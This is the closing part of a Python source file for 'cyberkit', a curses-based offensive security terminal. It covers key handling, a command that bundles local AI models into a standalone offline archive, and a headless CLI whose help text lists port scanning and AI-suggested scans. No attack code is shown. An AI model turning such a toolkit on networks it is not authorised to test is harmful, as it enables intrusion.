        if ch == curses.KEY_UP:
            self._field(-1)
            return
        if ch == curses.KEY_DOWN:
            self._field(1)
            return
        if ch == curses.KEY_LEFT:
            self._tool(-1)
            return
        if ch == curses.KEY_RIGHT:
            self._tool(1)
            return
        if ch in (curses.KEY_PPAGE, curses.KEY_NPAGE):
            step = 10 if ch == curses.KEY_NPAGE else -10
            self.scroll = max(0, min(len(self.out), self.scroll + step))
            return
        if ch in (127, 8):
            if self.tool["fields"]:
                k = self.tool["fields"][self.field_idx][0]
                self.buffers[k] = self.buffers.get(k, "")[:-1]
            return
        if 32 <= ch <= 126 and self.tool["fields"]:
            k = self.tool["fields"][self.field_idx][0]
            self.buffers[k] = self.buffers.get(k, "") + chr(ch)

    def _pick(self, idx):
        if idx == self.sel:
            return
        self.sel = idx
        self.tool = TOOLS[idx]
        self._reset_fields()
        self.out, self.tags, self.tss, self.scroll = [], [], [], 0
        self.analyst = _ai_brief(self.tool["key"])
        self.status = "ARMED"

    def _field(self, d):
        if not self.tool["fields"]:
            return
        self.field_idx = (self.field_idx + d) % len(self.tool["fields"])

    def _tool(self, d):
        vis = self._visible()
        if not vis:
            return
        pos = vis.index(self.sel) if self.sel in vis else 0
        self._pick(vis[(pos + d) % len(vis)])

    def loop(self):
        boot_tick = 0
        while self.running:
            self._drain()
            if self.boot:
                boot_tick += 1
                if self.boot_i < len(BOOT_LINES):
                    self.boot_i += 1
                elif boot_tick >= len(BOOT_LINES) + 6:
                    self.boot = False
            self.draw()
            try:
                ch = self.scr.getch()
            except curses.error:
                ch = -1
            self.handle(ch)


# --------------------------------------------------------------------------------------
# headless CLI
# --------------------------------------------------------------------------------------
def _cli_bundle(args):
    """build or inspect a standalone cyberkit that carries the models inside it."""
    models, out = [], None
    verify = None
    i = 0
    while i < len(args):
        a = args[i]
        if a in ("--model", "-m") and i + 1 < len(args):
            models += [x.strip() for x in args[i + 1].split(",") if x.strip()]
            i += 2
            continue
        if a in ("--out", "-o") and i + 1 < len(args):
            out = args[i + 1]
            i += 2
            continue
        if a in ("--verify", "-v") and i + 1 < len(args):
            verify = args[i + 1]
            i += 2
            continue
        if not a.startswith("-") and out is None and verify is None:
            models.append(a)
        i += 1
    if verify:
        meta = _bundle_manifest(verify)
        if not meta:
            print("not a bundle: no manifest found in " + verify)
            return 2
        print("bundle built %s" % meta.get("built", "?"))
        for m in meta.get("models", []):
            print("  %-42s %9.1f MB  sha256 %s" %
                  (m.get("name"), m.get("size", 0) / 1048576.0,
                   str(m.get("sha256"))[:16]))
        print("total %d model(s)" % len(meta.get("models", [])))
        return 0
    picks = _bundle_targets(",".join(models))
    if not picks:
        print("no gguf models found under ~/models/gguf - drop one there first")
        return 2
    total = 0
    for p in picks:
        total += os.path.getsize(p)
    out = out or os.path.join(os.path.dirname(os.path.abspath(__file__)),
                              "cyberkit-standalone.pyz")
    free = shutil.disk_usage(os.path.dirname(os.path.abspath(out))).free
    print("models to embed:")
    for p in picks:
        print("  %-46s %8.1f MB" % (p, os.path.getsize(p) / 1048576.0))
    print("output      %s" % out)
    print("bundle size %8.1f MB   free %8.1f MB" %
          (total / 1048576.0, free / 1048576.0))
    if free < total + 200 * 1048576:
        print("not enough free space, aborting")
        return 2
    path, embedded = _bundle_build(picks, out)
    print("wrote %s (%d model(s) inside, %.1f MB)" %
          (path, len(embedded), os.path.getsize(path) / 1048576.0))
    print("run it anywhere:  python3 %s" % path)
    print("the models extract once into %s and the AI runs fully offline" % _BUNDLE_CACHE)
    return 0


def cli(argv):
    if argv[0] in ("--help", "-h") or (argv[0] == "help" and len(argv) < 2):
        print("cyberkit v3.8 - offensive security terminal with coder135 + omni core")
        print("")
        print("usage:")
        print("  python3 cyberkit.py                       launch the UI")
        print("  python3 cyberkit.py --list                every module, one line each")
        print("  python3 cyberkit.py --list LAB            only the modules of one tab")
        print("  python3 cyberkit.py bundle --model a.gguf  build a standalone with the AI inside")
        print("  python3 cyberkit.py bundle --verify file   inspect a bundle manifest")
        print("  python3 cyberkit.py help <module>         full explanation, inputs, example")
        print("  python3 cyberkit.py <module> [k=v ...]    run one module headless")
        print("")
        print("  python3 cyberkit.py ai action=ask q=\"what does softap do?\"")
        print("  python3 cyberkit.py ai action=suggest q=\"scan 10.0.0.1 top ports\"")
        print("  python3 cyberkit.py omni action=remember content=\"my lab subnet is 10.0.0.0/24\"")
        print("  python3 cyberkit.py omni action=ask q=\"what do you remember about my lab?\"")
        print("")
        print("ui keys: F1/^G dossier   ^A coder135 ai   F2/^F find   ^B/^N or F3/^T tabs")
        print("         ENTER run   TAB field   arrows select   PgUp/Dn scroll")
        print("         ^R rerun   ^E export   ^L clear   ^Q quit")
        return 0
    if argv[0] == "bundle":
        return _cli_bundle(argv[1:])
    if argv[0] == "help":
        key = argv[1]
        tool = TOOL_BY_KEY.get(key)
        if not tool:
            print("unknown module %r. try --list" % key)
            return 2
        print("%s  [%s]  --  %s" % (tool["name"], tool["cat"], key))
        print("")
        print(textwrap.fill(HELP.get(key, "no description"), 88))
        print("")
        if tool["fields"]:
            print("inputs:")
            for k, label, default in tool["fields"]:
                print("  %-10s %-44s default: %s" % (k, label, default))
        else:
            print("inputs: none")
        print("")
        print("example:")
        print("  python3 cyberkit.py %s" % key)
        return 0
    if argv[0] in ("--list", "-l", "list"):
        want = (argv[1] if len(argv) > 1 else "").strip().upper()
        rows = [t for t in TOOLS if not want or t["cat"] == want or want == "ALL"]
        if want and not rows:
            print("no tab named %r. tabs: %s" % (want, " ".join(TABS)))
            return 2
        for t in rows:
            print("%-12s [%s] %-18s %s" % (t["key"], t["cat"], t["name"], t["desc"]))
        print("")
        if want and want != "ALL":
            print("%d modules in tab %s" % (len(rows), want))
        else:
            print("%d modules across %d tabs: %s" %
                  (len(TOOLS), len(TABS), " ".join(TABS)))
        return 0
    key = argv[0]
    tool = TOOL_BY_KEY.get(key)
    if not tool:
        print("unknown tool %r. try --list" % key); return 2
    cfg = {f[0]: f[2] for f in tool["fields"]}
    for arg in argv[1:]:
        if "=" in arg:
            k, v = arg.split("=", 1)
            cfg[k] = v
    def emit(text, tag="out"):
        line = str(text)
        if not line.startswith("["):
            if tag == "err":
                line = "[!] " + line
            elif tag == "ok":
                line = "[+] " + line
        print(line)
    tool["func"](cfg, emit)
    return 0

def main():
    if len(sys.argv) > 1:
        sys.exit(cli(sys.argv[1:]))
    if not sys.stdin.isatty():
        print("cyberkit: no tty for the UI. run one tool headless:")
        print("  python3 cyberkit.py --list")
        print("  python3 cyberkit.py portscan host=127.0.0.1 ports=1-1024")
        sys.exit(1)
    curses.wrapper(lambda scr: App(scr).loop())

if __name__ == "__main__":
    main()
